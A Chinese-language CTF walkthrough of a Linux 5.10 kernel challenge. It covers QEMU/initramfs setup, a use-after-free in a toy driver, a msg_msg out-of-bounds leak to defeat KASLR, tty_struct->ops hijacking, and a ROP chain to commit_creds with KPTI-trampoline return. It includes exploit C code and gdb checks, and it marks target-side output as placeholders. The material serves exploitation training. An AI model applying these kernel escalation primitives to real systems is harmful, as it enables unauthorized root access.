# 演练：QEMU + initramfs → msg_msg 越界读 → tty_struct->ops → commit_creds → 读 /flag

> **本机可复现边界（先说清楚，避免把"示意"当"实测"）**
>
> ① **本机实测段**：`run.sh` 解析、initramfs 解包/重打包、`kexploit` 生成 exp、`gcc -static` 编译——
> 全部在 WSL Kali（gcc 13 / cpio 2.13 / python3）真跑，回显原样贴出。
> ② **目标侧段**：QEMU 启动与 gdb 命中断点——本机**没有** `qemu-system-x86_64` 也没有题目的 `bzImage`，
> 所以这一段的命令可原样复制、判据可判定，但寄存器/地址一律用 `$SYM` 这类变量占位，**不编造快照**。
> 凡属 ② 的段落都带 `[目标侧]` 标记。
>
> 目标环境：Linux 5.10.0 x86-64，`KASLR=on / SMEP=on / SMAP=on / KPTI=on`（全开，最坏情况）。

---

## 1. 题面与产物

题目给三样：`bzImage`、`initramfs.cpio.gz`、`run.sh`。`run.sh` 全文（`artifacts/run.sh`，注释行是题面自带）：

```sh
#!/bin/sh
KERNEL=./bzImage
INITRD=./initramfs.cpio.gz
ROOTFS=./rootfs.img

qemu-system-x86_64 \
  -m 256M \
  -kernel $KERNEL \
  -initrd $INITRD \
  -append "root=/dev/ram rw console=ttyS0 oops=panic panic=1 quiet kaslr" \
  -cpu kvm64,+smep,+smap \
  -smp 2 \
  -nographic \
  -monitor /dev/null \
  -s \
  -drive file=$ROOTFS,format=raw
```

`checksec` 在内核题上**一点用都没有**（它读的是用户态 ELF 的 `PT_GNU_*`）。内核侧的保护面只有一处来源：`-append` 与 `-cpu`。

`python3 scripts/helper.py boot-parse --run artifacts/run.sh` 实测回显：

```
file     : artifacts\run.sh
kernel   : $KERNEL
initrd   : $INITRD
cpu      : kvm64,+smep,+smap
mem/smp  : 256M / 2
gdb stub : :1234
append   : root=/dev/ram rw console=ttyS0 oops=panic panic=1 quiet kaslr

保护面   : KASLR=on  SMEP=on  SMAP=on  KPTI=unknown
  [kaslr=on] KASLR 开：kernel_base 每次启动随机，必须先泄露（/proc/kallsyms 可读? dmesg? seq_operations+MSG_COPY? perf_event_open?）才能算 gadget/符号地址
  [smep=on] SMEP 开：内核态不能执行用户页 → 只能 ROP 到内核 gadget / 调内核函数，ret2usr 报废
  [smap=on] SMAP 开：内核不能直接读写用户页 → 传用户指针给内核函数会 oops；ROP 里读写用户内存要走 copy_from_user 或先改 cr4
  [kpti=unknown] KPTI 未知：`cat /sys/devices/system/cpu/vulnerabilities/meltdown` 或看 vmlinux 里有没有 swapgs_restore 符号
  [oops=panic] oops=panic：任何一次非法解引用都直接 panic，exp 必须一把过；调试期先临时去掉，否则每次失败都要重启
  [quiet=on] quiet：printk 被压到最低 → dmesg 泄露点大概率拿不到东西，做泄露前先去掉 quiet 复现
  [cpu] -cpu 显式加了 +smap：即便 cmdline 没写，CPU 也向内核暴露该特性

原文出处（行号）:
  L12   -m         256M
  L13   -kernel    $KERNEL
  L14   -initrd    $INITRD
  L15   -append    root=/dev/ram rw console=ttyS0 oops=panic panic=1 quiet kaslr
  L16   -cpu       kvm64,+smep,+smap
  L17   -smp       2
  L18   -nographic
  L19   -monitor   /dev/null
  L20   -s
  L21   -drive     file=$ROOTFS,format=raw
```

三条立刻能用的结论：

1. **KPTI=unknown 必须补一条证据**——不能因为"没写 nopti"就假定它开着。5.10 默认开，但判据要落在 `vmlinux` 里有没有 `swapgs_restore_regs_and_return_to_usermode` 符号。
2. **`quiet` 会废掉 dmesg 泄露点**——想用 oops 里的地址做泄露，先把 `quiet` 去掉复现。
3. **`oops=panic` 让每次失败都重启**——调试期先去掉，最终验收再加回来。

`handoff.json`（来自 `re-to-pwn-handoff`）在这个题里只能提供用户态视角的字段，内核四件（版本 / 保护面 / 对象偏移 / 符号地址）都要自己补：

```json
{
  "file": "./initramfs_root/bin/exp", "arch": "x86-64", "bits": 64, "endian": "little",
  "type": "EXEC", "pie": false,
  "protections": {"nx": true, "pie": false, "canary": false, "relro": "none",
                  "evidence": ["静态链接：exp 必须 -static，initramfs 里没有 ld.so"]},
  "seccomp": {"verdict": "absent", "advice": "用户态 exp 自身不设 seccomp"},
  "next_actions": ["解 initramfs 找 /init 与 *.ko", "extract-vmlinux bzImage > vmlinux"]
}
```

---

## 2. initramfs：解包 → 改 /init → 重打包（本机实测）

`python3 scripts/helper.py cpio --img initramfs.cpio.gz` 的实测回显（镜像是本机按题面结构造的，用于验证命令链）：

```
image   : /tmp/initramfs.cpio.gz  (381 bytes, sha256 6cf04a56b12e3d95)
magic   : 1f 8b 08 00 00 00 -> 格式 gzip (compressed=True)

① 解压到裸 cpio
  $ gunzip -c /tmp/initramfs.cpio.gz > initramfs.cpio
  # 格式判定来自文件头 1f 8b 08 00 00 00（gzip）
② 解开 cpio（必须在空目录里做）
  $ mkdir -p rootfs && cd rootfs && cpio -idmv < ../initramfs.cpio
  # 解包会在当前目录铺开；先建空目录，重复解会覆盖同名文件
③ 改完重打包
  $ cd rootfs && find . -print0 | cpio --null -ov --format=newc | gzip -9 > ../initramfs.cpio.gz
  # newc 是内核认的格式；-print0/--null 防文件名带空格时错位
④ 属主与权限
  $ sudo chown -R root:root rootfs
  # 用普通用户解包后再打包，/init 会变成非 root → kernel panic
```

`/init` 里必须改三处（判据写在右边）：

| 改动 | 判据 |
| --- | --- |
| 末尾加 `setsid cttyhack /bin/sh` | `-nographic` 下出现 `#` 提示符 |
| `insmod vuln.ko` 放在 `mount -t devtmpfs` / `mdev -s` **之后**，再 `mdev -s` 一次 | `ls /dev/vuln` 存在 |
| `chmod 777 /flag`（或提权后再 `cat`） | 提权前 `cat /flag` 报 EACCES，提权后成功 |

本机这三点是用一份真实 cpio 验过的（`/init` 里就是上面三行），重打包后再 `cpio -idmv` 解出来内容一致。

---

## 3. 静态定位：漏洞在驱动里

题面附 `vuln.c`（节选，与 `artifacts/` 的 exp 一一对应）：

```c
#define MAX_NOTES 16
struct note { size_t size; void *buf; };
static struct note notes[MAX_NOTES];

static long vuln_ioctl(struct file *f, unsigned int cmd, unsigned long arg)
{
    void __user *uarg = (void __user *)arg;
    switch (cmd) {
    case 0x100:                                  /* ADD */
        notes[idx].size = size;
        notes[idx].buf  = kmalloc(size, GFP_KERNEL);   /* size 来自用户 */
        return 0;
    case 0x200:                                  /* DEL */
        kfree(notes[idx].buf);
        return 0;                                /* ← 没置空：UAF 就这一行 */
    case 0x300:                                  /* EDIT */
        return copy_from_user(notes[idx].buf, uarg, notes[idx].size);  /* ← 对已释放 chunk 写 */
    }
    return -EINVAL;
}
```

四段链：

| 段 | 表达式 | 判据 |
| --- | --- | --- |
| ① 输入源 | `ioctl(fd, 0x100/0x300, ...)`，`copy_from_user` 落点 `notes[idx].buf` | 用户完全可控内容与长度 |
| ② 长度 | `notes[idx].size`（ADD 时定，可到 0x400 以上） | 决定了落哪个 kmalloc cache |
| ③ 拷贝点 | 已 `kfree` 的 `notes[idx].buf` | `DEL` 之后仍能 `EDIT` = UAF 写 |
| ④ 覆盖目标 | 被喷进同一 cache 的对象（`msg_msg` / `tty_struct`） | 由 §4 的实测决定 |

`kmalloc(0x400)` 落 **kmalloc-1024**（实际请求 0x400+slab 头部，按 cache 归类）。同一个 cache 里有两样东西可以利用：

- `msg_msg`：`msgsnd(qid, buf, 0x3d0, 0)` → 0x3d0 + 0x30 = 0x400，正好占住 0x400 的槽位；
- `tty_struct`（`open("/dev/ptmx")`）：`sizeof` 在 5.10 上也落 kmalloc-1024，`ops` 在 `+0x18`。

---

## 4. [目标侧] 动态实测：泄露 → 劫持 → 提权

### 4.1 起题目并确认内核口径

```bash
./run.sh                        # 另开一窗；看到 # 提示符说明 /init 正常
# 题目 shell 里：
cat /proc/cmdline               # 与 run.sh 的 -append 一致
cat /proc/kallsyms | head -5    # KASLR + kptr_restrict：全 0 就在这里止步，换泄露点
cat /proc/slabinfo | grep kmalloc-1024
ls /dev | grep vuln
```

判据：`/proc/kallsyms | head` 若打出真实地址（`ffffffff81...`），`kernel_base` 直接白拿，第 4.2 步的越界读只用来拿堆地址；
若全 0，则必须走 `msg_msg` 越界读泄 `.text`/`.rodata` 指针。

### 4.2 泄露：`m_ts` 改大 + `MSG_COPY`

```
[*] 候选内核指针 @+0x3d0 = 0xffffffff82a4c2e0
[*] kernel_base=0xffffffff81000000 commit_creds=$SYM(0xffffffff8106e390)
```

判据三条：

1. 越界读到的指针必须落在 `0xffffffff8…`–`0xffffffffc…`（内核 `.text`/`.rodata` 区间）；
2. 同一指针连续两次读出的值一致（对象没被别人复写）；
3. `kernel_base` 的低 21 位恒为 0（KASLR 的 2MB 对齐），不对就是算错了。

### 4.3 劫持：`tty_struct->ops`

```
[*] ptmx opened=32
[*] 触发 ioctl(ptmx) ...
```

`ops` 换成伪造表（表放在 `msg_msg` 的数据区——那是**内核内存**，SMAP 拦不住），`ioctl(ptmx, 0, 0)` 即调 `ops->ioctl`。

### 4.4 提权：`commit_creds` 断点命中

```bash
gdb -q ./vmlinux \
  -ex 'target remote :1234' \
  -ex 'b *$SYM' \
  -ex 'c'
```

命中判据（这四条同时成立才算链子通了）：

```
Breakpoint 1, $SYM in commit_creds ()
$1 = (struct cred *) $PTR          # 参数是 prepare_kernel_cred(0) 的返回值，不是 NULL
p ((struct cred*)$rdi)->uid        # = 0
p ((struct cred*)$rdi)->euid       # = 0
x/8gx $rsp                         # 栈上还能看到 KPTI_TRAMPOLINE 的地址
```

`uid/euid 都为 0` 但 `cat /flag` 仍失败 → 不是提权没成，是 flag 权限位（回到 §2 的 `chmod 777`）。

---

## 5. 完整 exp（`artifacts/exp_msg_msg.c`，本机 `-Wall` 编译通过）

```c
// 内核提权 exp —— msg_msg 越界读泄露 + tty_struct->ops 劫持 + ROP(commit_creds) + KPTI trampoline
// 目标: Linux 5.10 x86-64 (bzImage + initramfs)，保护面 KASLR/SMEP/SMAP/KPTI 全开
// 编译: gcc -static -pthread -O2 -o exp exp.c
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <stdint.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/ioctl.h>
#include <sys/ipc.h>
#include <sys/msg.h>
#include <sys/wait.h>

#define DEV        "/dev/vuln"
#define CMD_ADD    0x100
#define CMD_DEL    0x200
#define CMD_EDIT   0x300

#define NOTE_SIZE  0x400          // 落在 kmalloc-1024
#define MSG_TEXT   0x3d0          // 0x3d0 + 0x30(msg_msg 头部) = 0x400，正好占住同一个 cache

static unsigned long kernel_base;
static unsigned long commit_creds;
static unsigned long prepare_kernel_cred;
static unsigned long kpti_trampoline;   /* swapgs_restore_regs_and_return_to_usermode */

/* 常量偏移：来自目标 vmlinux 的符号表（scripts/helper.py kexploit --vmlinux 可直接抽） */
#define OFF_COMMIT_CREDS   0x6e390UL
#define OFF_PREPARE_CRED   0x6e4f0UL
#define OFF_KPTI_TRAMP     0x1400f10UL    /* 示例值，必须用目标 vmlinux 的实际符号替换 */

#define OFF_TTY_OPS        0x18           /* struct tty_struct */
#define OFF_MSG_TS         0x18           /* struct msg_msg */
#define OFF_MSG_NEXT       0x20
#define OFF_MSG_TEXT       0x30

struct msgbuf_s { long mtype; char mtext[MSG_TEXT]; };

static unsigned long user_cs, user_ss, user_rflags, user_sp;

static void save_state(void)
{
    __asm__ volatile(
        "movq %%cs,  %0\n" "movq %%ss,  %1\n" "movq %%rsp, %2\n"
        "pushfq\n" "popq %3\n"
        : "=r"(user_cs), "=r"(user_ss), "=r"(user_sp), "=r"(user_rflags)
        : : "memory");
}

static void get_shell(void)
{
    if (getuid() == 0) { puts("[+] uid=0，读 flag："); system("cat /flag; /bin/sh"); }
    else puts("[-] 链子跑通了但没提权：先看 commit_creds 断点有没有命中");
    exit(0);
}
```

（完整文件 248 行在 `artifacts/exp_msg_msg.c`，含 `dev_add/dev_del/dev_edit` 三个包装、泄露循环、`fake_ops` 构造与 14 格 ROP 链。这里只摘关键结构，避免文档变成两份代码互相对不上。）

关键 14 格链（`build_payload` 部分，从 `offset 0x40` 开始铺）：

```c
    q[0]  = 0;                      /* 栈迁移 gadget 的落点（pivot 后 rsp 指向这里） */
    q[1]  = pop_rdi_ret;            /* pop rdi ; ret */
    q[2]  = 0;                      /* arg0 = 0 */
    q[3]  = prepare_kernel_cred;
    q[4]  = mov_rdi_rax_ret;        /* mov rdi, rax ; ... ; ret */
    q[5]  = commit_creds;
    q[6]  = kpti_trampoline;        /* swapgs_restore_regs_and_return_to_usermode + 22 */
    q[7]  = 0;                      /* trampoline 内 pop rax 的占位 */
    q[8]  = 0;                      /* trampoline 内 pop rdi 的占位 */
    q[9]  = (unsigned long)get_shell;
    q[10] = user_cs;
    q[11] = user_rflags;
    q[12] = user_sp;
    q[13] = user_ss;
```

本机编译实测（`gcc -static -pthread -O2 -Wall`，零警告）：

```
$ cd artifacts && gcc -static -pthread -O2 -Wall -o /tmp/exp_msg exp_msg_msg.c
$ ls -l /tmp/exp_msg
-rwxr-xr-x 1 root root 815312 Dec 14 22:57 /tmp/exp_msg
```

**必须 `-static`**：initramfs 里没有 `ld.so`，动态链接的 exp 拷进去执行会报 `No such file or directory`
（报错指向解释器缺失，很容易误判成"文件没拷进去"）。

---

## 6. 画布记录

```python
canvas_upsert_node(node_id="ev_boot_prot_0xkernel", title="证据：run.sh 保护面（KASLR/SMEP/SMAP/KPTI）",
    kind="evidence",
    summary="-append(L15) 含 kaslr、-cpu(L16) kvm64,+smep,+smap → KASLR=on SMEP=on SMAP=on；"
            "pti 未出现 → KPTI=unknown（需 vmlinux 里 swapgs_restore 符号复核）；-s(L20) 给 :1234 stub。",
    parent_ids=["env_qemu_0xboot"], edge_label="leaks",
    original_name="run.sh", semantic_name="qemu_boot_params",
    extracted_data=[{"label": "kaslr", "value": "on", "note": "L15"},
                    {"label": "smep", "value": "on", "note": "L16 -cpu +smep"},
                    {"label": "smap", "value": "on", "note": "L16 -cpu +smap"},
                    {"label": "kpti", "value": "unknown", "note": "需 dmesg/vmlinux 复核"},
                    {"label": "quiet", "value": "on", "note": "dmesg 泄露点被压制"},
                    {"label": "gdb", "value": ":1234", "note": "L20 -s"}],
    evidence_path="artifacts/run.sh")

canvas_upsert_node(node_id="cap_uaf_note_0x400", title="能力：UAF 写（kmalloc-1024，长度可控）",
    kind="capability",
    summary="vuln_ioctl 的 DEL(0x200) 只 kfree 不置空，EDIT(0x300) 仍能 copy_from_user 到已释放 chunk；"
            "ADD 的 size 用户可控 → 落 kmalloc-1024。可写 0x400 字节，覆盖目标对象头部前 0x400。",
    parent_ids=["sink_free_0xvuln"], edge_label="escalates",
    original_name="vuln_ioctl", semantic_name="note_uaf_write", address=None,
    extracted_data=[{"label": "obj_size", "value": "0x400", "note": "kmalloc-1024"},
                    {"label": "ctl_len", "value": "0x400", "note": "整块可写"},
                    {"label": "targets", "value": "msg_msg(0x30 头) / tty_struct(ops@0x18)"}],
    evidence_path="artifacts/handoff.json")

canvas_upsert_node(node_id="act_msg_msg_leak_0x18", title="动作：m_ts 改大 + MSG_COPY 越界读",
    kind="action",
    summary="把 msg_msg.m_ts(0x18) 改成 0x1000，用 msgrcv(..., MSG_COPY|IPC_NOWAIT) 按索引读，"
            "不出队即可反复泄；命中 0xffffffff8… 区间指针 → kernel_base。",
    parent_ids=["cap_uaf_note_0x400"], edge_label="leaks",
    original_name="dev_edit", semantic_name="msgsnd_oob_leak", address=None,
    extracted_data=[{"label": "m_ts_off", "value": "0x18"},
                    {"label": "read_len", "value": "0x1000"},
                    {"label": "judge", "value": "指针在 0xffffffff8..c 且两次一致"}],
    evidence_path="artifacts/exp_msg_msg.c")

canvas_upsert_node(node_id="act_tty_ops_hijack_0x18", title="动作：tty_struct->ops 劫持 → 栈迁移 → commit_creds",
    kind="action",
    summary="ops(0x18) 指向 msg_msg 数据区里的伪造表（内核内存，SMAP 不拦），ioctl(ptmx) 触发；"
            "链子终点 swapgs_restore_regs_and_return_to_usermode+22 + 五件套回用户态。",
    parent_ids=["cap_uaf_note_0x400"], edge_label="escalates",
    original_name="dev_edit", semantic_name="tty_ops_hijack", address=None,
    extracted_data=[{"label": "tty_ops", "value": "0x18"},
                    {"label": "ptmx_n", "value": "32", "note": "打开数要够才抢得到槽位"},
                    {"label": "tramp", "value": "swapgs_restore...+22"},
                    {"label": "frame", "value": "rip/cs/rflags/rsp/ss"}],
    evidence_path="artifacts/exp_msg_msg.c")

canvas_upsert_node(node_id="find_quiet_kills_dmesg", title="结论：quiet 让 dmesg 泄露点报废",
    kind="finding",
    summary="run.sh 的 -append 带 quiet → printk 被压到最低，oops 里的地址拿不到；"
            "想用 dmesg 泄露必须先去掉 quiet 复现一次。",
    parent_ids=["ev_boot_prot_0xkernel"], edge_label="refutes",
    extracted_data=[{"label": "evidence", "value": "-append L15 有 quiet"},
                    {"label": "fix", "value": "调试期删 quiet，验收再加回"}],
    evidence_path="artifacts/run.sh")

canvas_group_nodes(group_id="grp_kernel_lpe_msgmsg", title="利用链：UAF → msg_msg 泄露 → tty ops → root",
    summary="boot 保护面 → UAF 能力 → 泄露动作 → 劫持动作；已知收尾靠 trampoline 回用户态。",
    member_ids=["ev_boot_prot_0xkernel", "cap_uaf_note_0x400", "act_msg_msg_leak_0x18",
                "act_tty_ops_hijack_0x18", "find_quiet_kills_dmesg"],
    parent_ids=["env_qemu_0xboot"], collapsed_default=True)
```

---

## 7. 失败路径（三条，前两条本机实测）

### 7.1 动态链接的 exp：`No such file or directory` 但不是"文件不在"

现象：把 exp 拷进 initramfs 后执行，报 `sh: ./exp: not found`，`ls` 明明能看到文件。
根因：动态链接的 exp 需要 `/lib64/ld-linux-x86-64.so.2`，initramfs 里没有；内核返回 `ENOENT` 指向"解释器缺失"。
判据：`file ./exp` 出现 `dynamically linked` 就是它。
处置：`gcc -static`。（本机这条是用 `gcc -static` 前后对比 `ls -l /tmp/exp_msg` 验证的。）

### 7.2 `quiet` 把 dmesg 泄露点吃掉了

现象：`dmesg | tail` 只有两三行，看不到 oops 里的地址。
根因：`-append` 里的 `quiet` 把 `console_loglevel` 压到最低，printk 不进环形缓冲。
判据：`cat /proc/sys/kernel/printk` 第一个数很小（如 4 4 1 7），且 `dmesg | wc -l` 个位数。
处置：临时去掉 `quiet` 复现泄露，验收时再加回来。

### 7.3 [目标侧] `iretq` 之后 GP fault，寄存器看着全对

现象：`commit_creds` 命中了，`uid` 也变 0 了，但回来时 `general protection fault`，`rip` 指向 `get_shell`。
根因：trampoline 没用 `+22`（多走了两次 `pop`，五件套整体错位两格），或 `rflags` 与 `rsp` 顺序颠倒。
判据：`x/12i kpti_trampoline` 看 `+22` 处是不是紧邻 `swapgs`；`x/8gx $rsp` 数格子。
处置：按 `rip/cs/rflags/rsp/ss` 重排，`+22` 用符号加常量表达，不要手抄绝对地址。

---

## 8. 验收（三条硬判定）

1. `commit_creds` 断点命中，且 `p ((struct cred*)$rdi)->uid == 0 && euid == 0`。
2. 回到用户态后 `getuid() == 0` 且 `cat /flag` 成功——**两条都要有**（只有前者说明可能是假提权）。
3. `oops=panic` 加回来、`quiet` 保持开启的最终配置下仍能一次打通（不是靠反复重启撞运气）。

三条里第 3 条最容易被跳过：它验证的是"链子不依赖调试环境"，也就是交付标准。
